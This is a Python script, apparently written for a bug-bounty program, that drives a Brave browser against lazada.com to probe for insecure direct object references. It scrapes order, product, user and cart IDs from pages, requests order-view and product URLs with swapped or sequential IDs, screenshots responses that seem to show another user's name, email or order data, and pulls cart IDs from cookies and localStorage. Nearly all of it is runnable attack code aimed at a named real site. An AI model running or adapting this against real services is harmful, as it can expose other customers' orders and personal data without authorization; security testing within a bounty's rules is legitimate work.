"""
🎯 LAZADA IDOR TESTER
Detector automatizado de IDOR (Insecure Direct Object References)

TARGET: https://www.lazada.com
PROGRAM: YesWeHack - Bounty hasta $10K USD

IDOR TYPES TESTED:
1. Order IDs - Acceso a ordenes de otros usuarios
2. Cart IDs - Manipulación de carritos ajenos  
3. User/Profile IDs - Acceso a perfiles de otros
4. Product/Review IDs - Modificación no autorizada

TÉCNICAS:
- ID incrementales (123, 124, 125...)
- ID manipulation (cambiar user_id en requests)
- Authorization testing (acceder con token A a recurso de usuario B)
"""

import sys, io, subprocess, time, json, re
from datetime import datetime

sys.stdout = io.TextIOWrapper(sys.stdout.buffer, encoding='utf-8')

try:
    from DrissionPage import ChromiumPage, ChromiumOptions
except ImportError:
    print("❌ DrissionPage no instalado")
    sys.exit(1)


def connect_brave():
    """Conecta a Brave"""
    tasklist = subprocess.run(['tasklist'], capture_output=True, text=True).stdout
    
    if 'brave.exe' not in tasklist:
        print("\n❌ Brave no está abierto")
        return None
    
    co = ChromiumOptions()
    co.set_browser_path(r"C:\Program Files\BraveSoftware\Brave-Browser\Application\brave.exe")
    
    try:
        return ChromiumPage(addr_or_opts=co)
    except Exception as e:
        print(f"❌ Error: {e}")
        return None


def extract_ids_from_page(page):
    """Extrae IDs potenciales de la página actual"""
    
    print("   🔍 Extrayendo IDs de la página...")
    
    ids = {
        'order_ids': [],
        'product_ids': [],
        'user_ids': [],
        'cart_ids': [],
        'other_ids': []
    }
    
    try:
        # Extraer IDs del HTML, JavaScript y URLs
        found_ids = page.run_js('''
            (() => {
                const ids = {
                    order: [],
                    product: [],
                    user: [],
                    cart: [],
                    other: []
                };
                
                // Scan HTML
                const html = document.documentElement.innerHTML;
                
                // Patterns para diferentes tipos de IDs
                const patterns = {
                    order: /order[_-]?id[=:]\\s*["']?(\\d+)/gi,
                    product: /product[_-]?id[=:]\\s*["']?(\\d+)/gi,
                    user: /user[_-]?id[=:]\\s*["']?(\\d+)/gi,
                    cart: /cart[_-]?id[=:]\\s*["']?(\\d+)/gi
                };
                
                // Extraer IDs
                for (const [type, pattern] of Object.entries(patterns)) {
                    let match;
                    while ((match = pattern.exec(html)) !== null) {
                        const id = match[1];
                        if (!ids[type].includes(id)) {
                            ids[type].push(id);
                        }
                    }
                }
                
                // IDs en URLs
                const links = document.querySelectorAll('a[href]');
                links.forEach(a => {
                    const href = a.href;
                    
                    // Extraer números que podrían ser IDs
                    const urlIds = href.match(/[?&]\\w*id[=](\\d+)/gi);
                    if (urlIds) {
                        urlIds.forEach(id => {
                            const num = id.match(/\\d+/)[0];
                            if (!ids.other.includes(num)) {
                                ids.other.push(num);
                            }
                        });
                    }
                });
                
                // Limitar resultados
                for (const key in ids) {
                    ids[key] = ids[key].slice(0, 10);
                }
                
                return ids;
            })()
        ''')
        
        if found_ids:
            ids['order_ids'] = found_ids.get('order', [])
            ids['product_ids'] = found_ids.get('product', [])
            ids['user_ids'] = found_ids.get('user', [])
            ids['cart_ids'] = found_ids.get('cart', [])
            ids['other_ids'] = found_ids.get('other', [])
            
            total = sum(len(v) for v in ids.values())
            print(f"      ✅ {total} IDs  encontrados")
            
            for id_type, id_list in ids.items():
                if id_list:
                    print(f"         {id_type}: {len(id_list)} IDs")
        
    except Exception as e:
        print(f"      ⚠️ Error: {e}")
    
    return ids


def test_id_manipulation(page, base_url, param_name, test_ids):
    """Testea manipulación de IDs"""
    
    print(f"\n   🔍 Testing param: {param_name}")
    
    findings = []
    
    for test_id in test_ids[:5]:  # Test primeros 5 IDs
        try:
            # Construir URL con ID manipulado
            test_url = f"{base_url}?{param_name}={test_id}"
            
            print(f"      Testing ID: {test_id}...")
            
            page.get(test_url, timeout=10)
            time.sleep(2)
            
            # Verificar si obtuvimos acceso
            response_data = page.run_js('''
                (() => {
                    const body = document.body.innerText;
                    
                    return {
                        hasUserData: body.toLowerCase().includes('name') && 
                                     body.toLowerCase().includes('email'),
                        hasOrderData: body.toLowerCase().includes('order') &&
                                      body.toLowerCase().includes('total'),
                        hasError: body.toLowerCase().includes('error') ||
                                  body.toLowerCase().includes('unauthorized') ||
                                  body.toLowerCase().includes('forbidden'),
                        statusCode: window.performance?.getEntriesByType?.('navigation')?.[0]?.responseStatus || 200
                    };
                })()
            ''')
            
            # Si no hay error y hay datos, posible IDOR
            if not response_data.get('hasError') and \
               (response_data.get('hasUserData') or response_data.get('hasOrderData')):
                
                print(f"         🚨 POSIBLE IDOR DETECTADO!")
                
                screenshot = f'idor_{param_name}_{test_id}_{int(time.time())}.png'
                page.get_screenshot(path=screenshot)
                
                findings.append({
                    'type': 'IDOR',
                    'parameter': param_name,
                    'test_id': test_id,
                    'url': test_url,
                    'screenshot': screenshot,
                    'severity': 'HIGH',
                    'data_exposed': {
                        'user_data': response_data.get('hasUserData'),
                        'order_data': response_data.get('hasOrderData')
                    }
                })
                
                break  # Stop en primer hit
            
        except Exception as e:
            print(f"         ⚠️ Error: {str(e)[:50]}")
    
    return findings


def scan_lazada_idor(page):
    """Scan completo de IDOR en Lazada"""
    
    print("\n" + "="*70)
    print("🔍 LAZADA IDOR SCANNER")
    print("="*70)
    
    all_findings = []
    
    # 1. Extraer IDs de páginas clave
    print("\n[1/4] Extrayendo IDs de páginas...")
    
    key_pages = [
        ('https://www.lazada.com/products/i12345.html', 'Producto'),
        ('https://cart.lazada.com/', 'Carrito'),
        ('https://my.lazada.com/customer/order/index', 'Órdenes')
    ]
    
    all_ids = {
        'order_ids': [],
        'product_ids': [],
        'user_ids': [],
        'cart_ids': [],
        'other_ids': []
    }
    
    for url, name in key_pages:
        try:
            print(f"\n   📄 {name}...")
            page.get(url, timeout=10)
            time.sleep(2)
            
            page_ids = extract_ids_from_page(page)
            
            # Merge IDs
            for key in all_ids:
                all_ids[key].extend(page_ids.get(key, []))
            
        except Exception as e:
            print(f"      ⚠️ Error: {e}")
    
    # 2. Test parameter manipulation - Order IDs
    print("\n[2/4] Testing Order ID manipulation...")
    
    if all_ids['order_ids']:
        try:
            findings = test_id_manipulation(
                page,
                'https://my.lazada.com/customer/order/view',
                'order_id',
                all_ids['order_ids']
            )
            all_findings.extend(findings)
        except Exception as e:
            print(f"   ⚠️ Error: {e}")
    else:
        print("   ℹ️ No order IDs found")
    
    # 3. Test Product IDs
    print("\n[3/4] Testing Product ID manipulation...")
    
    if all_ids['product_ids']:
        try:
            # Test sequential IDs
            base_id = int(all_ids['product_ids'][0]) if all_ids['product_ids'] else 10000
            sequential_ids = [str(base_id + i) for i in range(-2, 3)]
            
            findings = test_id_manipulation(
                page,
                'https://www.lazada.com/products',
                'item_id',
                sequential_ids
            )
            all_findings.extend(findings)
        except Exception as e:
            print(f"   ⚠️ Error: {e}")
    else:
        print("   ℹ️ No product IDs found")
    
    # 4. Test Cart manipulation
    print("\n[4/4] Testing Cart ID manipulation...")
    
    try:
        page.get('https://cart.lazada.com/', timeout=10)
        time.sleep(3)
        
        # Intentar extraer cart_id del cookie/localStorage
        cart_data = page.run_js('''
            (() => {
                // Buscar cart_id en cookies
                const cookies = document.cookie;
                const cartMatch = cookies.match(/cart[_-]?id[=]([\\w\\-]+)/i);
                
                // Buscar en localStorage
                let cartId = null;
                try {
                    const storage = JSON.stringify(localStorage);
                    const storageMatch = storage.match(/cart[_-]?id["':]\\s*["']?([\\w\\-]+)/i);
                    if (storageMatch) cartId = storageMatch[1];
                } catch(e) {}
                
                return {
                    cookie_cart_id: cartMatch ? cartMatch[1] : null,
                    storage_cart_id: cartId
                };
            })()
        ''')
        
        if cart_data.get('cookie_cart_id') or cart_data.get('storage_cart_id'):
            print("   🎯 Cart ID encontrado en cookies/storage")
            print("      ⚠️ Requiere testing manual con múltiples cuentas")
            
            all_findings.append({
                'type': 'IDOR (Potential)',
                'location': 'Cart',
                'severity': 'MEDIUM',
                'note': 'Cart ID found - manual testing required with multiple accounts',
                'cart_data': cart_data
            })
        else:
            print("   ℹ️ No cart ID obvio encontrado")
            
    except Exception as e:
        print(f"   ⚠️ Error: {e}")
    
    return all_findings


def save_findings(findings):
    """Guardar hallazgos"""
    output_file = f'lazada_idor_findings_{int(time.time())}.json'
    
    with open(output_file, 'w', encoding='utf-8') as f:
        json.dump(findings, f, indent=2, ensure_ascii=False)
    
    return output_file


def main():
    """Función principal"""
    
    print("="*70)
    print("🎯 LAZADA IDOR TESTER")
    print("   Target: www.lazada.com")
    print("   Vulnerability: Insecure Direct Object References")
    print("="*70)
    print(f"⏰ {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
    
    # Conectar
    print("[PASO 1] Conectando a Brave...")
    page = connect_brave()
    
    if not page:
        print("\n❌ Abre Brave e intenta de nuevo")
        return
    
    print("✅ Conectado\n")
    
    # Scan
    print("[PASO 2] Ejecutando IDOR scan...")
    findings = scan_lazada_idor(page)
    
    # Guardar
    print("\n[PASO 3] Guardando resultados...")
    output_file = save_findings(findings)
    print(f"✅ Guardado en: {output_file}")
    
    # Resumen
    print("\n" + "="*70)
    print("📊 RESUMEN IDOR SCAN")
    print("="*70)
    
    if findings:
        print(f"\n🚨 VULNERABILIDADES POTENCIALES: {len(findings)}\n")
        
        for idx, finding in enumerate(findings, 1):
            print(f"{idx}. {finding['type']}")
            print(f"   Severidad: {finding.get('severity', 'N/A')}")
            if 'parameter' in finding:
                print(f"   Parámetro: {finding['parameter']}")
                print(f"   Test ID: {finding.get('test_id', 'N/A')}")
            if 'screenshot' in finding:
                print(f"   Screenshot: {finding['screenshot']}")
            if 'note' in finding:
                print(f"   Nota: {finding['note']}")
            print()
    else:
        print("\n✅ No se encontraron IDORs obvios")
        print("\n⚠️ IMPORTANTE:")
        print("   - IDOR requiere typicamente autenticación")
        print("   - Necesitas crear 2+ cuentas para testing completo")
        print("   - Accede con Cuenta A, obtén order_id/user_id")
        print("   - Loguea con Cuenta B, intenta acceder a recursos de A")
    
    print(f"\n📁 Detalles en: {output_file}")
    print("\n⏰ Presiona CTRL+C para salir\n")
    
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n\n👋 ¡Scan completado!")


if __name__ == "__main__":
    main()
